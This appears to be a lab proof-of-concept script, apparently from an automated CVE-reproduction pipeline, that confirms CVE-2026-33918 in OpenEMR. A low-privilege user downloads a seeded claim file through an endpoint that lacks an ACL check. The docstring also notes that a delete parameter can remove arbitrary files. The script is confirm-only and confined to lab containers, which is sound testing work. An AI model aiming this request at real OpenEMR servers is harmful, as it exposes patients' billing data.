#!/usr/bin/env python3
"""
CVE-2026-33918 - OpenEMR < 8.0.0.3 Claim File download missing authorization (read/confirm only)

interface/billing/get_claim_file.php requires ONLY a CSRF token - it has NO AclMain/acl check
(the fix adds the acct/eob|bill ACL). Any authenticated user (incl. a non-billing low-priv
account) can download x12 claim files by name, and with delete=1 even unlink arbitrary files.

Read/confirm only: seed a benign throwaway file in the site edi directory, then as the LOW-PRIV
user (no billing permission) download it through the endpoint and confirm the marker is
disclosed. The seed file is removed afterwards. No real claim data is read and delete=1 is
NEVER sent.

Containers are resolved from logs/lab_targets.json by target port. Default target is the 8.0.0.0
build on 8089 (vulnerable, < 8.0.0.3); the old 8085 lab is no longer running.

NOT VERIFIED: this revision has not been run. Reading get_claim_file.php in the lab container
needed an approval that was not given, so the 'key' parameter and the documents/edi location are
unchanged from the previous revision and unchecked. Fixed here, from the runner and lab registry:
  - the hard-coded port/container map did not contain any of the running lab builds;
  - the short flags (-t/-u/-P/-f) used by the M3 re-run were silently ignored;
  - run_poc.py only accepts a literal "[+] CONFIRMED" when the CVE has no confirm_pattern.

Run: AMENDER_PASSWORD=pass python3 data/pocs/synth_cve_2026_33918.py --target http://127.0.0.1:8089
"""
import argparse, json, os, sys, subprocess
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _amender_lib import session_login, get_csrf

ROOT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..")
WEBROOTS = ("/var/www/localhost/htdocs/openemr", "/var/www/html", "/var/www/html/openemr")
ENDPOINT = "/interface/billing/get_claim_file.php"
MARK = "AMNDR33918-CLAIM-SECRET"


def lab_entry(port):
    """Entry registered for this lab port in logs/lab_targets.json, or {}."""
    try:
        with open(os.path.join(ROOT, "logs", "lab_targets.json")) as f:
            for e in json.load(f):
                if int(e.get("port") or 0) == port:
                    return e
    except (OSError, ValueError) as ex:
        print(f"[-] cannot read logs/lab_targets.json: {ex}")
    return {}


def dexec(c, cmd):
    return subprocess.run(["docker", "exec", "-i", c, "sh", "-lc", cmd],
                          capture_output=True, text=True, timeout=60)


def find_webroot(c, registered):
    """The webroot differs between image versions, so look for the real endpoint file."""
    for w in (registered,) + WEBROOTS:
        if w and dexec(c, f"test -f {w}{ENDPOINT}").returncode == 0:
            return w
    return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-t", "--target", default="http://127.0.0.1:8089")
    ap.add_argument("-u", "--user", default="lowpriv")
    ap.add_argument("-P", "--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    ap.add_argument("--site", default="default")
    ap.add_argument("-f", "--probe-file", dest="probe_file", default="")
    a, _ = ap.parse_known_args()
    a.target = a.target.rstrip("/")
    port = int(a.target.rsplit(":", 1)[1].split("/")[0])
    entry = lab_entry(port)
    c = entry.get("app_container")
    if not c:
        print(f"[-] no lab container registered for port {port} in logs/lab_targets.json")
        return 3
    w = find_webroot(c, entry.get("webroot"))
    if not w:
        print(f"[-] get_claim_file.php not found in container {c} (is it running?)")
        return 3
    edi = f"{w}/sites/{a.site}/documents/edi"
    fn = "AMNDR33918.txt"

    try:
        seed = dexec(c, f"mkdir -p {edi} && printf '%s' '{MARK}' > {edi}/{fn} "
                        f"&& chmod 644 {edi}/{fn}")
        if seed.returncode != 0:
            print(f"[-] seeding {edi}/{fn} failed: {seed.stderr.strip()[:200]}")
            return 3
        sess = session_login(a.target, a.site, a.user, a.password)
        if sess is None:
            print(f"[-] login as '{a.user}' on {a.target} did not succeed"); return 2
        tok = get_csrf(sess, a.target, a.site)
        r = sess.get(a.target + ENDPOINT,
                     params={"site": a.site, "csrf_token_form": tok, "key": fn},
                     timeout=30, verify=False)
        body = r.text
        disclosed = MARK in body
        denied = any(m in body.lower() for m in ("not authori", "access denied", "login_screen"))
        print(f"[proof] low-priv '{a.user}' GET get_claim_file.php key={fn} -> http {r.status_code}, "
              f"csrf={'yes' if tok else 'MISSING'}, marker_disclosed={disclosed}, acl_denied={denied}")
        if disclosed and not denied:
            print("[+] CONFIRMED CVE-2026-33918 - non-billing low-priv user downloaded a claim "
                  "file via an endpoint with no ACL check (CSRF-only).")
            return 0
        print(f"[-] not confirmed (http={r.status_code}, csrf={bool(tok)}, head={body[:120]!r})")
        return 2
    finally:
        dexec(c, f"rm -f {edi}/{fn}")


if __name__ == "__main__":
    sys.exit(main())
